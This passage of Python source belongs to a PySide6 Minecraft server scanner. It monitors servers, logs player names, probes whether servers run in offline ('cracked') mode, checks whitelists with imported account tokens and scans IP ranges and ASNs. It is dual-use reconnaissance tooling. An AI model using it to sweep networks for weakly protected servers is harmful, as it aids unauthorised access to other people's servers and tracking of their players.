            "motd": "",
            "last_status": "unknown",
            "last_ping": 0,
            "players_online": 0,
            "max_players": 0,
            "version": "N/A",
            "cracked": False,
            "cracked_message": "",
            "cracked_last_check": 0,
            "player_log": {},
            "current_players": []
        }
    return entries[ip]

def update_server_monitor_entry(state, ip, result, timestamp):
    entry = _ensure_monitor_server_entry(state, ip)
    entry["motd"] = result.get("motd", "")
    entry["version"] = result.get("version", "N/A")
    entry["players_online"] = result.get("players", 0)
    entry["max_players"] = result.get("max_players", 0)
    entry["last_status"] = "online"
    entry["last_ping"] = timestamp
    entry["cracked"] = result.get("cracked")
    entry["cracked_message"] = result.get("cracked_message", "")
    entry["cracked_last_check"] = result.get("cracked_last_check", timestamp if "cracked_message" in result else entry.get("cracked_last_check", 0))
    sample = result.get("players_sample") or []
    log = entry.setdefault("player_log", {})
    current_ids = []
    for player_id, player_name in sample:
        uid = (player_id or "").strip()
        name = (player_name or "").strip()
        if not uid or not name:
            continue
        log[uid] = {"name": name, "last_seen": timestamp}
        current_ids.append(uid)
    entry["current_players"] = current_ids

def mark_server_offline_in_state(state, ip, timestamp):
    entry = _ensure_monitor_server_entry(state, ip)
    entry["last_status"] = "offline"
    entry["last_ping"] = timestamp
    entry["current_players"] = []

def format_timestamp(ts):
    if not ts:
        return "n/a"
    try:
        return time.strftime("%Y-%m-%d %I:%M:%S %p", time.localtime(ts))
    except Exception:
        return str(ts)

SERVER_MONITOR_TAB_INSTANCE = None

def register_monitor_tab(tab):
    global SERVER_MONITOR_TAB_INSTANCE
    SERVER_MONITOR_TAB_INSTANCE = tab

def add_ips_to_monitor_list(ips):
    if not ips:
        return 0, 0, 0
    state = load_server_monitor_state()
    added = 0
    invalid = 0
    duplicates = 0
    for raw in ips:
        ip = get_ip_only(raw)
        if not ip or not is_valid_ip_port(ip):
            invalid += 1
            continue
        if ip in state.get("servers", {}):
            duplicates += 1
            continue
        _ensure_monitor_server_entry(state, ip)
        added += 1
    if added:
        save_server_monitor_state(state)
        if SERVER_MONITOR_TAB_INSTANCE:
            try:
                SERVER_MONITOR_TAB_INSTANCE.reload_state()
            except Exception:
                pass
    return added, invalid, duplicates

def format_monitor_feedback(added, invalid, duplicates):
    if added:
        parts = [f"Added {added} server(s) to monitor list."]
        if duplicates:
            parts.append(f"{duplicates} already monitored.")
        if invalid:
            parts.append(f"{invalid} invalid entrie(s) skipped.")
        return " ".join(parts)
    parts = []
    if duplicates:
        parts.append(f"{duplicates} already monitored.")
    if invalid:
        parts.append(f"{invalid} invalid entrie(s) skipped.")
    if parts:
        return " ".join(parts)
    return "No new servers were added to the monitor list."

def verify_monitor_cracked_result(result):
    # Re-check cracked/online-mode status during each monitor ping cycle.
    ip = result.get("ip") if isinstance(result, dict) else None
    if not ip:
        return result

    probe_result = None
    message = ""
    checked_at = time.time()
    stored_before_probe = stored_cracked_verdict(ip)

    try:
        host, port = split_host_port(ip)
        probe_result, message = is_cracked_server(host, port)
    except Exception as exc:
        message = f"Cracked check error: {str(exc)[:80]}"

    if probe_result is True:
        result["cracked"] = True
        result["cracked_message"] = message or "CRACKED"
        result["cracked_last_check"] = checked_at
        if stored_before_probe is not True:
            record_cracked_server(ip, result["cracked_message"])
        return result

    if probe_result is False:
        result["cracked"] = False
        result["cracked_message"] = message or "ONLINE-MODE"
        result["cracked_last_check"] = checked_at
        if stored_before_probe is not False:
            try:
                update_server_cracked(ip, "No", result["cracked_message"])
            except Exception:
                pass
        return result

    # A status-sample hint is not authoritative: mixed samples are normal on
    # online-mode servers behind proxies, so an inconclusive login probe
    # leaves the stored verdict unchanged instead of promoting the hint.
    if stored_before_probe is not None:
        label = "cracked" if stored_before_probe else "online-mode"
        result["cracked"] = stored_before_probe
        result["cracked_message"] = (
            f"{message}; stored verdict: {label}" if message
            else f"Stored verdict: {label}")
        result["cracked_last_check"] = checked_at
        return result

    result["cracked"] = None
    result["cracked_message"] = message or "UNKNOWN MODE"
    result["cracked_last_check"] = checked_at
    return result

def verify_monitor_cracked_results(results, progress_cb=None):
    # Runs cracked checks in parallel so the monitor does not serially hang on slow servers.
    if not results:
        return []

    verified = []
    total = len(results)
    done = 0
    workers = min(max(1, CRACKED_VERIFY_WORKERS), total)

    with ThreadPoolExecutor(max_workers=workers) as executor:
        future_to_result = {executor.submit(verify_monitor_cracked_result, result): result for result in results}
        for fut in as_completed(future_to_result):
            try:
                verified.append(fut.result())
            except Exception:
                verified.append(future_to_result[fut])
            done += 1
            if progress_cb:
                try:
                    progress_cb(done, total)
                except Exception:
                    pass

    return verified

# ==================== NBT Export ====================

def list_txt_files():
    return [f for f in os.listdir() if f.endswith(".txt")]

def choose_input_file():
    txt_files = list_txt_files()
    if not txt_files:
        print("No .txt files found in the current folder.")
        exit(1)
    print("Available .txt files:")
    for idx, fname in enumerate(txt_files, 1):
        print(f"  {idx}) {fname}")
    choice = input("Select a file by number: ").strip()
    try:
        index = int(choice) - 1
        return txt_files[index]
    except (IndexError, ValueError):
        print("Invalid selection.")
        exit(1)

def backup_or_restore():
    if os.path.exists(BACKUP_PATH):
        if ask_yes_no("Backup already exists. Restore it before continuing?"):
            shutil.copyfile(BACKUP_PATH, SERVERS_DAT_PATH)
            print("Backup restored.")
        else:
            print("Proceeding with current servers.dat.")
    else:
        if ask_yes_no("No backup found. Create a backup of servers.dat before modifying?"):
            shutil.copyfile(SERVERS_DAT_PATH, BACKUP_PATH)
            print(f"Backup saved to: {BACKUP_PATH}")

def load_servers():
    _require_nbtlib()
    if not os.path.exists(SERVERS_DAT_PATH):
        print("servers.dat not found. Creating new one.")
        return nbtlib.File({"servers": nbtlib.List[Compound]()})
    try:
        nbt_file = nbtlib.load(SERVERS_DAT_PATH)
        if "servers" not in nbt_file:
            nbt_file["servers"] = nbtlib.List[Compound]()
        return nbt_file
    except Exception as e:
        print(f"Error loading servers.dat: {e}")
        print("❌ Aborting to prevent overwrite.")
        exit(1)

def already_exists(server_list, ip):
    return any(entry['ip'] == ip for entry in server_list)

def import_to_minecraft_servers_dat():  # kept original cli flow - whatever?
    if not _NBTLIB_AVAILABLE:
        print("nbtlib is not installed (pip install nbtlib) — Export to servers.dat is unavailable.")
        return
    print("\n=== Minecraft Server List Importer ===")
    backup_or_restore()
    input_file = choose_input_file()
    print(f"Importing from: {input_file}")
    nbt_data = load_servers()
    if "servers" not in nbt_data:
        nbt_data["servers"] = nbtlib.List[Compound]()
    servers = nbt_data["servers"]
    existing_ips = {entry['ip'] for entry in servers}
    added_count = 0
    skipped_ignored = 0
    with open(input_file, "r", encoding="utf-8") as f:
        for line in f:
            ip = line.strip()
            if " |" in ip:
                ip = ip.split(" |")[0]
            ip_extracted = _extract_ip_port_from_text(ip)
            if ip_extracted:
                ip = ip_extracted
            if not is_valid_ip_port(ip):
                continue
            if is_ignored(ip):
                skipped_ignored += 1
                continue
            if ip in existing_ips:
                continue
            new_entry = Compound({
                "name": String(f"Imported {ip}"),
                "ip": String(ip),
                "hidden": Byte(0),
                "acceptTextures": Byte(1)
            })
            servers.append(new_entry)
            existing_ips.add(ip)
            added_count += 1
            print(f"Added {ip}")
    nbt_data.save(SERVERS_DAT_PATH)
    print(f"\n✅ Added {added_count} new servers.")
    if skipped_ignored:
        print(f"⚠️ Skipped {skipped_ignored} entrie(s) from ignore list.")
    print(f"📦 Total entries in servers.dat: {len(servers)}")

# GUI-friendly import
def import_file_to_servers_dat(path, do_backup=True):
    if not _NBTLIB_AVAILABLE:
        return False, "nbtlib is not installed (pip install nbtlib) — Export to servers.dat is unavailable."
    if do_backup and not os.path.exists(BACKUP_PATH):
        try:
            if os.path.exists(SERVERS_DAT_PATH):
                shutil.copyfile(SERVERS_DAT_PATH, BACKUP_PATH)
        except Exception as e:
            return False, f"Backup failed: {e}"

    try:
        nbt_data = load_servers()
        if "servers" not in nbt_data:
            nbt_data["servers"] = nbtlib.List[Compound]()
        servers = nbt_data["servers"]
        existing_ips = {entry['ip'] for entry in servers}
        added = 0
        skipped_ignored = 0
        with open(path, "r", encoding="utf-8") as f:
            for line in f:
                ip = get_ip_only(line.strip())
                if not is_valid_ip_port(ip):
                    continue
                if is_ignored(ip):
                    skipped_ignored += 1
                    continue
                if ip in existing_ips:
                    continue
                servers.append(Compound({
                    "name": String(f"Imported {ip}"),
                    "ip": String(ip),
                    "hidden": Byte(0),
                    "acceptTextures": Byte(1)
                }))
                existing_ips.add(ip)
                added += 1
        nbt_data.save(SERVERS_DAT_PATH)
        msg = f"Added {added} entries."
        if skipped_ignored:
            msg += f" Skipped {skipped_ignored} ignored."
        return True, msg
    except Exception as e:
        return False, f"Import failed: {e}"

# ==================== JSON search helpers ====================

from typing import List

def extract_ip_port_JSON(entry):
    return f"{entry.get('ip_str')}:{entry.get('port')}"

# Produce a fully formatted line directly from JSON entry
def extract_formatted_JSON(entry):  #
    ip_port = extract_ip_port_JSON(entry)
    data = entry.get("data", "")
    motd = parse_description_from_raw(data)
    players = parse_players(data)
    if "/" in players:
        online, maximum = players.split("/", 1)
    else:
        online, maximum = "N", "A"
    version = parse_version(data)
    return format_result_line(ip_port, motd, online, maximum, version)

def matches_JSON(entry, term):
    term_lower = term.lower()
    return (
        term_lower in str(entry.get("ip_str", "")).lower() or
        term_lower in str(entry.get("port", "")).lower() or
        term_lower in str(entry.get("data", "")).lower() or
        term_lower in str(entry.get("minecraft", "")).lower() or
        term_lower in str(entry.get("location", "")).lower() or
        term_lower in str(entry.get("version", "")).lower() or
        term_lower in str(entry.get("hostnames", "")).lower()
    )

def parse_boolean_expression_JSON(expression: str, entry) -> bool:
    tokens = re.findall(r'\(|\)|\w+(?:\.\w+)*|AND|OR|NOT', expression, flags=re.IGNORECASE)

    def eval_tokens(tokens_in):
        stack = []
        def resolve():
            result = stack.pop()
            while stack:
                op = stack.pop()
                if op == "AND":
                    result = result and stack.pop()
                elif op == "OR":
                    result = result or stack.pop()
            return result

        it = iter(tokens_in)
        for token in it:
            token_upper = token.upper()
            if token == "(":
                sub = []
                depth = 1
                for t in it:
                    if t == "(":
                        depth += 1
                    elif t == ")":
                        depth -= 1
                        if depth == 0:
                            break
                    sub.append(t)
                stack.append(eval_tokens(sub))
            elif token_upper in ("AND", "OR"):
                stack.append(token_upper)
            elif token_upper == "NOT":
                next_token = next(it)
                stack.append(not matches_JSON(entry, next_token))
            else:
                stack.append(matches_JSON(entry, token))
        return resolve()

    return eval_tokens(tokens)

def filter_entries_JSON(data: List[dict], query: str) -> List[str]:  
    out = []
    for entry in data:
        if parse_boolean_expression_JSON(query, entry):
            out.append(extract_formatted_JSON(entry))
    return out

def load_json_entries(file_path):
    if not os.path.exists(file_path):
        raise FileNotFoundError(f"File '{file_path}' not found.")
    entries = []
    with open(file_path, "r", encoding="utf-8") as f:
        for idx, line in enumerate(f, 1):
            line = line.strip()
            if not line:
                continue
            try:
                entries.append(json.loads(line))
            except json.JSONDecodeError as e:
                raise ValueError(f"Invalid JSON on line {idx}: {e}") from e
    return entries

def json_entries_to_rows(entries: List[dict]):
    rows = []
    seen = set()
    for entry in entries:
        formatted = extract_formatted_JSON(entry)
        ip, motd, players, version = parse_formatted_line(formatted)
        ip = get_ip_only(ip)
        if not is_valid_ip_port(ip):
            continue
        if is_ignored(ip):
            continue
        if ip in seen:
            continue
        rows.append((ip, motd, players, version))
        seen.add(ip)
    return rows

def json_search_load(file_path, query):
    if not os.path.exists(file_path):
        raise FileNotFoundError(f"File '{file_path}' not found.")
    with open(file_path, "r", encoding="utf-8") as f:
        data = [json.loads(line) for line in f if line.strip()]
    return filter_entries_JSON(data, query)

# ======================================

def append_with_reason(file_path, ip_port, reason, prefix):
    line = f"{ip_port} | {prefix}: {reason if reason else 'No reason'}".strip() 
    with open(file_path, "a", encoding="utf-8") as f:
        f.write(line + "\n")

def add_to_ignore(ip_port, reason):
    append_with_reason(IGNORE_FILE, ip_port, reason or "No reason", "Reason")
    refresh_ignore_set(ip_port)

def add_to_saved(ip_port, reason):
    append_with_reason(SAVED_FILE, ip_port, reason or "No reason", "Reason")
    
def parse_reason_line(line):
    ip = get_ip_only(line)
    reason = ""
    m = re.search(r"\|\s*Reason:\s*(.*)$", line)
    if m:
        reason = m.group(1).strip()
    return ip, reason

def load_reason_file(file_path):
    rows = []
    if os.path.exists(file_path):
        with open(file_path, "r", encoding="utf-8") as f:
            for ln in f:
                ln = ln.strip()
                if not ln:
                    continue
                ip, reason = parse_reason_line(ln)
                if is_valid_ip_port(ip):
                    rows.append((ip, reason))
    return rows

def save_reason_file(file_path, rows):
    with open(file_path, "w", encoding="utf-8") as f:
        for ip, reason in rows:
            f.write(f"{ip} | Reason: {reason or 'No reason'}\n")


# ==================== Qt server icons + GUI (PySide6) ====================
# ==================== Qt server icons ====================
# Qt port of _IconManager (previously tkinter PhotoImage based).
# Behavior is 1:1: per-IP favicon fetch with bounded caches, async lookup,
# icon shown on the IP cell of attached result tables.

class _IconManager:
    def __init__(self):
        self._cache_bytes = {}        # ip -> png bytes or None
        self._cache_icons = {}        # ip -> QIcon
        self._executor = ThreadPoolExecutor(max_workers=max(1, ICON_THREADS))
        self._attached = set()
        self._placeholder_icon = None

    def attach_to_tree(self, tree):
        if not ICON_ENABLED:
            return
        try:
            key = id(tree)
        except Exception:
            return
        if key in self._attached:
            return
        if not hasattr(tree, "_orig_insert"):
            try:
                tree._orig_insert = tree.insert
            except Exception:
                return

            mgr = self

            def _insert_wrapper(parent_ignored="", index_ignored="end", values=(), **kw):
                if "values" in kw:
                    values = kw["values"]
                new_iid = tree._orig_insert(parent_ignored, index_ignored, values=values)
                try:
                    if values and len(values) > 0:
                        ip = str(values[0])
                        if is_valid_ip_port(ip):
                            mgr._fetch_and_set_icon(tree, new_iid, ip)
                except Exception:
                    pass
                return new_iid

            try:
                tree.insert = _insert_wrapper  # type: ignore
            except Exception:
                return
        self._attached.add(key)

    def _fetch_and_set_icon(self, tree, iid, ip):
        if ip in self._cache_bytes:
            data = self._cache_bytes[ip]
            ui_after(0, lambda: self._apply_icon_to_item(tree, iid, ip, data))
            return

        def work():
            try:
                data = fetch_server_favicon_bytes(ip)
            except Exception:
                data = None
            if len(self._cache_bytes) >= MAX_ICON_CACHE_ENTRIES and ip not in self._cache_bytes:
                try:
                    self._cache_bytes.pop(next(iter(self._cache_bytes)), None)
                except Exception:
                    pass
            self._cache_bytes[ip] = data
            try:
                ui_after(0, lambda: self._apply_icon_to_item(tree, iid, ip, data))
            except Exception:
                pass

        try:
            self._executor.submit(work)
        except Exception:
            pass

    def _apply_icon_to_item(self, tree, iid, ip, png_bytes):
        try:
            icon = self._icon_for_ip(ip, png_bytes)
            tree.set_row_icon(iid, icon)
        except Exception:
            pass

    def _icon_for_ip(self, ip, png_bytes):
        if ip in self._cache_icons:
            return self._cache_icons[ip]
        icon = self._make_icon(png_bytes)
        if icon is None:
            icon = self._placeholder_icon_fn()
        if len(self._cache_icons) >= MAX_ICON_CACHE_ENTRIES and ip not in self._cache_icons:
            try:
                self._cache_icons.pop(next(iter(self._cache_icons)), None)
            except Exception:
                pass
        self._cache_icons[ip] = icon
        return icon

    def _make_icon(self, png_bytes):
        if not png_bytes:
            return None
        try:
            raw = bytes(png_bytes)
            if len(raw) > MAX_FAVICON_RESPONSE_BYTES:
                return None
            buffer = QBuffer()
            buffer.setData(QByteArray(raw))
            if not buffer.open(QBuffer.ReadOnly):
                return None
            reader = QImageReader(buffer)
            fmt = bytes(reader.format()).decode('ascii', errors='ignore').lower()
            if fmt not in ('png', 'jpeg', 'jpg'):
                return None
            size = reader.size()
            # Reject huge dimensions before decoding: a small PNG can
            # describe a multi-gigapixel image and exhaust the GUI process.
            if (not size.isValid()
                    or size.width() > ICON_MAX_DIM
                    or size.height() > ICON_MAX_DIM):
                return None
            img = reader.read()
            if img.isNull():
                return None
            pix = QPixmap.fromImage(img)
            if pix.isNull():
                return None
            try:
                pix = pix.scaled(
                    ICON_SIZE, ICON_SIZE,
                    Qt.KeepAspectRatio, Qt.SmoothTransformation,
                )
            except Exception:
                pass
            return QIcon(pix)
        except Exception:
            return None

    def _placeholder_icon_fn(self):
        if self._placeholder_icon is not None:
            return self._placeholder_icon
        try:
            pix = QPixmap(ICON_SIZE, ICON_SIZE)
            try:
                pix.fill(QColor(ICON_PLACEHOLDER))
            except Exception:
                pass
            self._placeholder_icon = QIcon(pix)
        except Exception:
            self._placeholder_icon = QIcon()
        return self._placeholder_icon


# singleton accessor
_ICON_MANAGER_SINGLETON = None


def _get_icon_manager():
    global _ICON_MANAGER_SINGLETON
    if _ICON_MANAGER_SINGLETON is None:
        _ICON_MANAGER_SINGLETON = _IconManager()
    return _ICON_MANAGER_SINGLETON


# ==================== GUI entry ====================


# ===== Qt port section: qt_account (PySide6, 1:1 behavior) =====
"""PySide6 port of AccountTab (scanner.py lines 4358-4636)
and sudo password dialog (lines 4637-4739). 1:1 behavior, Qt widgets only.

Backend symbols (reference as-is, provided by scanner.py):
    _load_mc_accounts, _save_mc_accounts, _account_key,
    import_prism_accounts, PRISM_ACCOUNTS_PATH, _normalize_mc_account,
    upsert_mc_accounts, import_tokens_from_text, probe_accounts_async,
    probe_account, open_whitelist_log_file
"""

import os
import threading

from PySide6.QtWidgets import (
    QApplication,
    QDialog,
    QHBoxLayout,
    QLabel,
    QLineEdit,
    QPlainTextEdit,
    QPushButton,
    QVBoxLayout,
    QWidget,
)
from PySide6.QtCore import Qt, QTimer



class AccountTab(QtBaseMixin, QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self._probe_results = {}   # account key -> (ok, message)
        self._row_keys = {}        # tree iid -> account key
        self.status_text = "Ready."
        self._build_ui()
        self.refresh()

    def _build_ui(self):
        layout = QVBoxLayout(self)

        bar = QHBoxLayout()
        layout.addLayout(bar)
        btn_import_prism = QPushButton("Import Prism Accounts")
        btn_import_prism.clicked.connect(self.import_prism)
        bar.addWidget(btn_import_prism)
        btn_import_tokens = QPushButton("Import Tokens")
        btn_import_tokens.clicked.connect(self.import_tokens)
        bar.addWidget(btn_import_tokens)
        btn_add_manual = QPushButton("Add Manual Token")
        btn_add_manual.clicked.connect(self.add_manual)
        bar.addWidget(btn_add_manual)
        btn_test = QPushButton("Test Selected")
        btn_test.clicked.connect(self.test_selected)
        bar.addWidget(btn_test)
        btn_probe = QPushButton("Probe All")
        btn_probe.clicked.connect(self.probe_accounts)
        bar.addWidget(btn_probe)
        btn_remove = QPushButton("Remove")
        btn_remove.clicked.connect(self.remove_selected)
        bar.addWidget(btn_remove)
        btn_remove_failed = QPushButton("Remove Failed")
        btn_remove_failed.clicked.connect(self.remove_failed)
        bar.addWidget(btn_remove_failed)
        btn_log = QPushButton("Open Whitelist Log")
        btn_log.clicked.connect(lambda: open_whitelist_log_file(self))
        bar.addWidget(btn_log)
        bar.addStretch(1)

        cols = ("name", "uuid", "source", "token_source", "status")
        self.tree = ResultTable()
        self.tree.set_columns(cols)
        layout.addWidget(self.tree, 1)

        self.status_label = QLabel(self.status_text)
        layout.addWidget(self.status_label)

    def refresh(self):
        data = _load_mc_accounts()
        self.tree.delete(*self.tree.get_children())
        self._row_keys = {}
        count = 0
        for account in data.get("accounts", []):
            key = _account_key(account)
            if not key:
                continue
            count += 1
            iid = self.tree.insert(
                "",
                "end",
                values=(
                    account.get("name", ""),
                    account.get("uuid", ""),
                    account.get("source", ""),
                    account.get("token_source", ""),
                    self._status_for(account, key)
                )
            )
            self._row_keys[iid] = key
        self.set_status(f"{count} account(s). Whitelist checks rotate across all of them.")

    def _status_for(self, account, key):
        for k in (key, account.get("uuid"), account.get("name")):
            if k and k in self._probe_results:
                ok, msg = self._probe_results[k]
                return ("OK" if ok else "FAILED") + (f": {msg}" if msg else "")
        if account.get("access_token") and account.get("uuid") and account.get("name"):
            return "unverified"
        if account.get("refresh_token"):
            return "unverified (refresh)"
        return "-"

    def _selected_key(self):
        sel = self.tree.selection()
        if not sel:
            return ""
        return self._row_keys.get(sel[0], "")

    def _selected_keys(self):
        keys = []
        for iid in self.tree.selection():
            key = self._row_keys.get(iid, "")
            if key:
                keys.append(key)
        return keys

    def import_prism(self):
        path = next((p for p in PRISM_ACCOUNTS_PATHS if os.path.exists(p)),
                    PRISM_ACCOUNTS_PATH)
        if not os.path.exists(path):
            picked = q_ask_open(
                self,
                "Pick Prism accounts.json",
                "accounts.json (accounts.json);;JSON (*.json);;All files (*.*)"
            )
            if not picked:
                return
            path = picked
        try:
            imported, skipped, saved = import_prism_accounts(path)
            self.refresh()
            total = len(_load_mc_accounts().get("accounts", []))
            shown = len(self.tree.get_children())
            names = ", ".join(a.get("name", "?") for a in imported[:5])
            msg = (f"Imported {len(imported)} Prism account(s)"
                   + (f": {names}" if names else "")
                   + f". Stored total: {total}, shown: {shown}.")
            if not saved:
                msg += " SAVE FAILED."
                q_error(self, "Accounts", _mc_save_error("save the imported accounts"))
            if shown < total:
                msg += " WARNING: table shows fewer than stored — tell me and paste this line."
            if skipped:
                detail = "; ".join(f"{label}: {reason}" for label, reason in skipped[:5])
                if len(skipped) > 5:
                    detail += f"; …and {len(skipped) - 5} more"
                msg += f" Skipped {len(skipped)}: {detail}"
            self.set_status(msg)
        except Exception as exc:
            q_error(self, "Accounts", f"Import failed: {exc}")
            self.set_status(f"Import failed: {exc}")

    def add_manual(self):
        name = q_ask_string(self, "Minecraft Account", "Minecraft username:")
        if not name:
            return
        profile_id = q_ask_string(self, "Minecraft Account", "Profile UUID (with or without dashes):")
        if not profile_id:
            return
        access_token = q_ask_string(self, "Minecraft Account", "Session/access token:", show="*")
        if not access_token:
            return
        refresh_token = q_ask_string(self, "Minecraft Account", "Refresh token (optional):", show="*") or ""
        account = _normalize_mc_account(name, profile_id, access_token, refresh_token)
        account["source"] = "manual"
        account["token_source"] = "manual"
        if refresh_token:
            account["msa_client_id"] = q_ask_string(
                self,
                "Minecraft Account",
                "MSA client id (optional; Prism fills this automatically):"
            ) or ""
        _, saved = upsert_mc_accounts([account])
        if not saved:
            q_error(self, "Accounts", _mc_save_error("add the account"))
            return
        self.refresh()

    def import_tokens(self):
        """Import access/refresh tokens pasted as text (JWT eyJ... or M.C... Artifacts)."""
        dialog = QDialog(self)
        dialog.setWindowTitle("Import Tokens")
        dialog.resize(560, 400)
        dialog.setModal(True)
        layout = QVBoxLayout(dialog)
        layout.addWidget(QLabel(
            "Paste tokens, one per line.\n"
            "  eyJ...            -> Minecraft access token\n"
            "  name:M.C...       -> MSA refresh token (Artifacts)\n"
            "  M.C...            -> MSA refresh token (no name)"
        ))
        text = QPlainTextEdit(dialog)
        layout.addWidget(text, 1)
        row = QHBoxLayout()
        layout.addLayout(row)

        def do_import():
            imported = import_tokens_from_text(text.toPlainText())
            if not imported:
                q_info(dialog, "Import Tokens", "No valid tokens found.")
                return
            _, saved = upsert_mc_accounts(imported)
            if not saved:
                q_error(dialog, "Import Tokens", _mc_save_error("import the tokens"))
                return
            dialog.accept()
            self.refresh()
            self.set_status(f"Imported {len(imported)} token(s). Probe them to fetch names/UUIDs.")

        btn_import = QPushButton("Import")
        btn_import.clicked.connect(do_import)
        row.addWidget(btn_import)
        btn_cancel = QPushButton("Cancel")
        btn_cancel.clicked.connect(dialog.reject)
        row.addWidget(btn_cancel)
        row.addStretch(1)
        dialog.exec()

    def probe_accounts(self):
        """Test/enrich all stored accounts (refresh M.C... tokens, verify JWT tokens)."""
        data = _load_mc_accounts()
        pairs = [(a, _account_key(a)) for a in data.get("accounts", []) if a.get("access_token") or a.get("refresh_token")]
        if not pairs:
            q_info(self, "Accounts", "No accounts to probe.")
            return
        self.set_status(f"Probing {len(pairs)} account(s)...")
        idx = [0]

        def on_update(acc, ok, msg):
            key = pairs[idx[0]][1] if idx[0] < len(pairs) else _account_key(acc)
            idx[0] += 1
            self.after(0, lambda a=acc, o=ok, m=msg, k=key: self._finish_probe(k, a, o, m))

        def on_progress(done, total):
            if done >= total:
                self.after(0, lambda: self.set_status(f"Probe complete: {total} account(s) tested."))

        probe_accounts_async([a for a, _ in pairs], on_update, progress_cb=on_progress)

    def _finish_probe(self, key, acc, ok, msg):
        self._probe_results[key] = (ok, msg)
        if acc.get("uuid"):
            self._probe_results[acc["uuid"]] = (ok, msg)
        if acc.get("name") and acc["name"] != key:
            self._probe_results[acc["name"]] = (ok, msg)
        self.refresh()
        self.set_status(f"Test {acc.get('name') or key}: {'OK' if ok else 'FAILED'} ({msg})")

    def test_selected(self):
        keys = self._selected_keys()
        if not keys:
            q_info(self, "Accounts", "Select one or more accounts first.")
            return
        data = _load_mc_accounts()
        by_key = {_account_key(a): a for a in data.get("accounts", [])}
        accounts = [a for k in keys if k in by_key for a in [by_key[k]]]
        accounts = [a for a in accounts if a.get("access_token") or a.get("refresh_token")]
        if not accounts:
            q_info(self, "Accounts", "No selected account has a token to test.")
            return
        self.set_status(f"Testing {len(accounts)} account(s)...")
        def worker():
            for a in accounts:
                acc, ok, msg = probe_account(a)
                k = _account_key(a)
                self.after(0, lambda a=acc, o=ok, m=msg, kk=k: self._finish_probe(kk, a, o, m))
        threading.Thread(target=worker, daemon=True).start()

    def remove_selected(self):
        keys = self._selected_keys()
        if not keys:
            q_info(self, "Accounts", "Select one or more accounts first.")
            return
        data = _load_mc_accounts()
        kept = [a for a in data.get("accounts", []) if _account_key(a) not in keys]
        removed = len(data.get("accounts", [])) - len(kept)
        data["accounts"] = kept
        data.pop("active_uuid", None)
        if not _save_mc_accounts(data):
            q_error(self, "Accounts", _mc_save_error("remove the account(s)"))
            return
        for k in keys:
            self._probe_results.pop(k, None)
        self.refresh()
        self.set_status(f"Removed {removed} account(s).")

    def remove_failed(self):
        """Remove every account whose last probe FAILED (bad/expired token)."""
        data = _load_mc_accounts()
        kept = []
        removed = []
        for a in data.get("accounts", []):
            key = _account_key(a)
            if self._status_for(a, key).startswith("FAILED"):
                removed.append(a.get("name") or key)
            else:
                kept.append(a)
        if not removed:
            q_info(self, "Accounts", "No failed accounts to remove.")
            return
        data["accounts"] = kept
        data.pop("active_uuid", None)
        if not _save_mc_accounts(data):
            q_error(self, "Accounts", _mc_save_error("remove the failed account(s)"))
            return
        self._probe_results = {}
        self.refresh()
        self.set_status(f"Removed {len(removed)} failed account(s).")




# ===== Qt port section: qt_network (PySide6, 1:1 behavior) =====
"""PySide6 port of NetworkScanTab (scanner.py lines 4740-5317).

1:1 logic port — only the widget framework changes (tkinter/ttk -> Qt).
Method names, button labels, columns, and background-thread logic preserved.
"""

import threading
from concurrent.futures import ThreadPoolExecutor

from PySide6.QtWidgets import (
    QApplication,
    QCheckBox,
    QComboBox,
    QGridLayout,
    QHBoxLayout,
    QLabel,
    QLineEdit,
    QPlainTextEdit,
    QPushButton,
    QVBoxLayout,
    QWidget,
)

class _TextVarAdapter:
    """Compat shim exposing Tk-style .get()/.set() over a QLineEdit."""

    def __init__(self, widget):
        self._w = widget

    def get(self):
        try:
            return self._w.text()
        except Exception:
            return ""

    def set(self, value):
        try:
            self._w.setText(str(value))
        except Exception:
            pass


class _ComboVarAdapter:
    """Compat shim exposing Tk-style .get()/.set() over a QComboBox."""

    def __init__(self, widget):
        self._w = widget

    def get(self):
        try:
            return self._w.currentText()
        except Exception:
            return ""

    def set(self, value):
        try:
            self._w.setCurrentText(str(value))
        except Exception:
            pass


class _BoolVarAdapter:
    """Compat shim exposing Tk-style .get()/.set() over a QCheckBox."""

    def __init__(self, widget):
        self._w = widget

    def get(self):
        try:
            return bool(self._w.isChecked())
        except Exception:
            return False

    def set(self, value):
        try:
            self._w.setChecked(bool(value))
        except Exception:
            pass


class _PlainTextVarAdapter:
    """Compat shim exposing Tk-style .get() over a QPlainTextEdit."""

    def __init__(self, widget):
        self._w = widget

    def get(self, *args, **kwargs):
        try:
            return self._w.toPlainText()
        except Exception:
            return ""


class NetworkScanTab(QtBaseMixin, QWidget):
    def __init__(self, parent=None):
        super().__init__(parent)
        self.scan_rows = []
        self._scan_row_map = {}
        self._current_scan_ip = None
        self._cracked_job_id = 0
        self._whitelist_job_id = 0
        self._scan_job_id = 0
        self._scan_stop = threading.Event()
        self._build_ui()

    # ---- Tk-compat var properties (read through to the Qt widgets) ----
    @property
    def ports_var(self):
        return _TextVarAdapter(self.ports_edit)

    @property
    def max_hosts_var(self):
        return _TextVarAdapter(self.max_hosts_edit)

    @property
    def backend_var(self):
        return _ComboVarAdapter(self.backend_combo)

    @property
    def masscan_rate_var(self):
        return _TextVarAdapter(self.masscan_rate_edit)

    @property
    def masscan_wait_var(self):
        return _TextVarAdapter(self.masscan_wait_edit)

    @property
    def minescan_rate_var(self):
        return _TextVarAdapter(self.minescan_rate_edit)

    @property
    def masscan_status_var(self):
        return _TextVarAdapter(self.masscan_status_label)

    @property
    def minescan_status_var(self):
        return _TextVarAdapter(self.minescan_status_label)

    @property
    def version_filter_var(self):
        return _ComboVarAdapter(self.version_filter_combo)

    @property
    def pre_version_var(self):
        return _TextVarAdapter(self.pre_version_edit)

    @property
    def only_players_var(self):
        return _BoolVarAdapter(self.only_players_check)

    @property
    def check_cracked_var(self):
        return _BoolVarAdapter(self.check_cracked_check)

    @property
    def check_whitelist_var(self):
        return _BoolVarAdapter(self.check_whitelist_check)

    def _build_ui(self):
        main = QVBoxLayout(self)

        # Top: targets text + ports / max hosts grid.
        top = QWidget(self)
        top_grid = QGridLayout(top)
        top_grid.setContentsMargins(8, 8, 8, 8)
        lbl_targets = QLabel(
            "Targets (IPs/CIDRs/ranges/ASNs \u2014 comma, space or newline separated):", top
        )
        top_grid.addWidget(lbl_targets, 0, 0)
        self.targets_text = QPlainTextEdit(top)
        self.targets_text.setMinimumHeight(4 * 18)
        self.targets_text.setPlaceholderText(
            "e.g. 1.2.3.4, 10.0.0.0/24, 10.0.1.1-10.0.1.20, AS13737")
